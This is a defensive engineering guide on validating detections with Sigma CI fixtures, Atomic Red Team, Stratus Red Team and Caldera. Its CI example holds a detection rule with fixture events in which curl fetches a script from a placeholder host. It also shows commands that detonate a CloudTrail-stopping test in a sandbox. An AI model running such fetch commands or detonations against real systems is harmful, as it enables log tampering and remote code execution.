---
title: Detection Validation and Purple-Team Testing
summary: "How a small team proves its logs, Sigma rules and alert routing actually work before a real incident: detection-as-code CI tests with Sigma test fixtures, single-technique validation with Atomic Red Team and Stratus Red Team, multi-step emulation with Apache Caldera, and safe purple-team loops."
sensitivity: public
skills:
  - ../../../skills/defensive_security/detection_and_monitoring/validate_detections/SKILL.md
external:
  - path: ../../../skills/offensive_security/SKILL.md
    by: author
    summary: >
      Offensive security methodology and attack techniques. Defensive
      validation tests our own logging, telemetry and alerting; offensive
      tradecraft belongs in the security domain.
last_verified: 2026-12-21
---

# Detection Validation and Purple-Team Testing

> **In short:** A detection rule that has only ever passed a syntax check is an untested guess: log pipelines break, field names drift, and webhooks silently fail. Validate in three cheap layers: run positive and negative sample events against every rule in CI, run single-technique atomic tests (Atomic Red Team on hosts, Stratus Red Team in a sandbox cloud account) to verify end-to-end telemetry and paging, and save multi-step adversary emulation (Apache Caldera) for periodic lab exercises.

This article builds on [detection engineering](detection_engineering.md#test-every-rule) and feeds back into [threat hunting](threat_hunting.md). For attack techniques and offensive engagement rules, see [offensive security](../../../skills/offensive_security/SKILL.md); this page covers defensive validation only. The procedure is the [validate_detections](../../../skills/defensive_security/detection_and_monitoring/validate_detections/SKILL.md) skill.

## Why detections silently break

Between writing a rule and paging an on-call engineer, four layers can fail without throwing an error:

1. **Telemetry missing.** Audit policy was never applied, `auditd` dropped events under load, or a cloud trail was turned off in a new region.
2. **Schema drift.** A shipper upgrade or application refactor renamed `src_ip` to `client.ip`, so the rule compiles and runs against zero matching fields.
3. **Conversion mismatch.** A Sigma rule converted cleanly, but the target log store handles case sensitivity, nested JSON, or time windows differently.
4. **Routing broken.** The rule fired inside the SIEM, but the webhook expired or the alert landed in an unmonitored channel.

Validation checks each layer deliberately, from cheapest (CI unit fixtures) to heaviest (live sandbox detonation).

## Layer 1: Detection-as-code CI tests

Every rule in git should ship with at least one event that **must trigger** it and one near-miss event that **must not trigger** it ([detection engineering](detection_engineering.md#test-every-rule)). In CI, verify three things on every pull request:

1. **Metadata and syntax.** Required fields (`title`, UUIDv4 `id`, `logsource`, `detection`, `level`, ATT&CK `tags`) and valid Sigma conversion (`sigma convert`) for your target backend.
2. **Positive and negative fixtures.** Using `sigma-cli`, "Sigma CLI can match log events directly against Sigma rules with the matching engine of pySigma, without conversion into a query language."[^sigma-cli] Run positive fixtures and assert a match; run negative fixtures with `--fail-on-match` so an overly broad edit fails the build.[^sigma-cli]
3. **Converted query check.** If your SIEM provides a dry-run or API validation endpoint, validate the converted query against a staging instance so backend-specific syntax errors never merge.

The Python script below shows the structure of a self-contained CI fixture runner: it evaluates a rule specification against `must_alert` and `must_not_alert` JSON events and prints a pass/fail summary.

<!-- check: run -->
```python
def match_rule(rule, event):
    """Minimal field-value and substring matcher for CI fixture checks."""
    for field, expected in rule["match"].items():
        actual = str(event.get(field, ""))
        if not any(pat.lower() in actual.lower() for pat in expected):
            return False
    for field, excluded in rule.get("exclude", {}).items():
        actual = str(event.get(field, ""))
        if any(pat.lower() in actual.lower() for pat in excluded):
            return False
    return True


RULE = {
    "name": "suspicious_curl_pipe_shell",
    "match": {"parent_exe": ["/bin/sh", "/bin/bash"], "argv": ["curl"]},
    "exclude": {"user": ["ci-runner"]},
}

FIXTURES = [
    ("positive_prod_shell", True, {"user": "www-data", "parent_exe": "/bin/sh", "argv": "curl -s https://example.invalid/s.sh"}),
    ("negative_ci_runner", False, {"user": "ci-runner", "parent_exe": "/bin/bash", "argv": "curl -fsSL https://example.invalid/tool"}),
    ("negative_normal_python", False, {"user": "www-data", "parent_exe": "/usr/bin/python3", "argv": "worker.py"}),
]

failures = 0
for label, expect, event in FIXTURES:
    got = match_rule(RULE, event)
    status = "PASS" if got == expect else "FAIL"
    if got != expect:
        failures += 1
    print(f"{status}: {label} (expected={expect}, got={got})")

assert failures == 0
```

Output:

<!-- check: output -->
```
PASS: positive_prod_shell (expected=True, got=True)
PASS: negative_ci_runner (expected=False, got=False)
PASS: negative_normal_python (expected=False, got=False)
```

In a real repository, replace the toy matcher above with `sigma match`:

<!-- check: skip: needs sigma-cli -->
```bash
# Assert negative fixtures do not fire (--fail-on-match exits 1 on any match)
sigma match --fail-on-match -p ecs_windows --product windows --category process_creation \
  -e tests/fixtures/benign.jsonl rules/windows/
```

## Layer 2: Single-technique atomic testing

CI fixtures prove your rule matches JSON you wrote yourself; they do not prove the host or cloud actually emits that JSON when an attack runs. Atomic tools execute one documented technique at a time in a controlled environment.

- **Atomic Red Team** (`redcanaryco/atomic-red-team`, MIT) is a library of MITRE ATT&CK-mapped tests designed so security teams can "quickly, portably, and reproducibly test their environments."[^art] Individual tests are small YAML-defined shell or PowerShell commands you can inspect and run directly from the command line or through the `Invoke-Atomic` execution framework (`invoke-atomicredteam`).[^art] Use it on test Linux, macOS, or Windows endpoints to verify Sysmon, `auditd`/Laurel, or EDR telemetry and confirm the alert hits your SIEM.
- **Stratus Red Team** (`datadog/stratus-red-team`, Apache-2.0) describes itself as `"Atomic Red Team™", but focused on cloud`: "Stratus Red Team is a self-contained binary. You can use it to easily detonate offensive attack techniques against a live cloud environment."[^stratus] It covers AWS, GCP, Azure, Entra ID, and Kubernetes with explicit `warmup`, `detonate`, `revert`, and `cleanup` commands so test infrastructure does not linger.[^stratus] Use it against a dedicated sandbox cloud account—never production—to verify CloudTrail, GuardDuty, or Sigma rules such as stopping logging or creating backdoor IAM credentials.

<!-- check: skip: needs stratus binary and a sandbox AWS account -->
```bash
# Detonate and immediately clean up a CloudTrail defense-evasion test in a sandbox account
stratus warmup aws.defense-evasion.cloudtrail-stop
stratus detonate aws.defense-evasion.cloudtrail-stop
stratus cleanup aws.defense-evasion.cloudtrail-stop
```

## Layer 3: Multi-step adversary emulation

Single atomic tests check one technique in isolation. When you want to test whether your detections correlate across stages or whether responders can trace an intrusion end to end, use an adversary emulation platform in an isolated lab range.

**Apache Caldera (Incubating)** (`mitre/caldera` / `apache/caldera`, Apache-2.0), originally developed at MITRE and currently undergoing incubation at the Apache Software Foundation, "is a cybersecurity framework that empowers cyber practitioners to save time, money, and energy through automated security assessments."[^caldera-site][^caldera-readme] Caldera runs an asynchronous C2 server with plugins (including an `atomic` plugin for Atomic Red Team abilities) to execute chained ATT&CK adversary profiles against lab agents.[^caldera-readme] For a small team, Caldera is heavier than needed for routine CI checks, so reserve it for quarterly purple-team exercises in a disposable lab rather than day-to-day rule validation.

## Running a small-team purple-team loop

A purple-team session is simply a structured feedback loop between running a test and reading the defender's console:

1. **Pick one technique and scope.** Choose an ATT&CK technique relevant to your stack and write down the exact test host or sandbox account, start time, and rollback command.
2. **Predict before detonating.** State what log event *should* appear, which rule *should* fire, and where the alert *should* route.
3. **Execute and observe.** Run the atomic test, record the UTC timestamp, and check the raw telemetry first, then the converted detection, then the alert channel.
4. **Classify the result.** Every test lands in one of four states: **alerted as expected**, **logged only (rule gap)**, **not logged (telemetry gap)**, or **prevented (control blocked it)**.
5. **Fix and re-test.** Patch the logging config, field mapping, or rule, commit a CI fixture from the real captured event, and re-run the test to prove the fix works.
6. **Clean up.** Run `cleanup` / `revert` and confirm no test users, keys, files, or rules remain.

## Safety and where data leaves your control

Adversary emulation executes real commands and cloud API calls, so scope it tightly:

- **Isolated targets only.** Run Atomic Red Team and Caldera on disposable test VMs, and run Stratus Red Team in an isolated sandbox cloud account with separate billing and IAM boundaries—never in production customer environments.
- **No external telemetry traps.** Review atomic test commands before running them: some community tests reach out to external URLs or download helper scripts. Keep test machines egress-restricted or substitute local test endpoints so internal hostnames and tokens do not leak outside.
- **Expect security alerts.** Running emulation tools on a host with commercial EDR or cloud threat detection triggers real alerts and may automatically quarantine the test box; notify anyone watching the pager before starting a purple-team window.

## Tool landscape

Maturity is as of 2026-12-21 from each project's repository via the GitHub API (`archived` status, latest release tag and date, and last push date).[^repos]

| Tool | What it is | License | Maintainer | Maturity as of 2026-12 |
|---|---|---|---|---|
| sigma-cli (`sigma match`) | Local Sigma rule matcher and CI gate | LGPL-2.1[^repos] | SigmaHQ | `v4.2.0`, 2026-12-13; active, commits to 2026-12-15[^repos] |
| Atomic Red Team | ATT&CK-mapped atomic endpoint tests | MIT[^repos] | Red Canary / community | Rolling library, no release tags; commits to 2026-12-21[^repos] |
| Stratus Red Team | Cloud/Kubernetes attack detonation CLI | Apache-2.0[^repos] | Datadog | `v2.39.0`, 2026-12-14; active[^repos] |
| Apache Caldera (Incubating) | Automated multi-step adversary emulation | Apache-2.0[^repos] | Apache Software Foundation (incubating; origin MITRE)[^caldera-site] | `5.3.0`, 2025-04-24; active, commits to 2026-12-18[^repos] |

## Common traps

- **Testing only happy-path fixtures.** Without negative near-miss events in CI, a rule tweak can quietly start paging on every normal deploy.
- **Running atomic tests in production.** A cleanup mistake or unexpected interaction with production workloads turns a drill into an outage.
- **Chasing 100% ATT&CK matrix coverage.** Validate the 10–15 techniques that match your real threat model and confirm every one pages reliably before expanding.
- **Skipping cleanup.** Leftover test IAM users, security group rules, or scheduled tasks create real risk and confuse future hunts.

## Further reading

- [Detection engineering](detection_engineering.md): writing Sigma rules, ATT&CK tagging, and alert routing.
- [Threat hunting](threat_hunting.md): investigating gaps discovered when a test fails to alert.
- [Offensive security](../../../skills/offensive_security/SKILL.md): authorized offensive methodology and attack tradecraft.

## References

[^sigma-cli]: SigmaHQ, *README*, SigmaHQ/sigma-cli repository. https://raw.githubusercontent.com/SigmaHQ/sigma-cli/main/README.md (accessed 2026-12-21).
[^art]: Red Canary, *README*, redcanaryco/atomic-red-team repository. https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/README.md (accessed 2026-12-21).
[^stratus]: Datadog, *Stratus Red Team Documentation*. https://stratus-red-team.cloud/ (accessed 2026-12-21).
[^caldera-site]: Apache Software Foundation, *Apache Caldera (Incubating)*. https://caldera.apache.org/ (accessed 2026-12-21).
[^caldera-readme]: Apache / MITRE, *README*, mitre/caldera repository. https://raw.githubusercontent.com/mitre/caldera/master/README.md (accessed 2026-12-21).
[^repos]: Repository metadata (archived flag, license identifier, last push date) and latest release data retrieved via the GitHub API on 2026-12-21 for SigmaHQ/sigma-cli, redcanaryco/atomic-red-team, datadog/stratus-red-team, and mitre/caldera (mirrored as apache/caldera). https://github.com (accessed 2026-12-21).
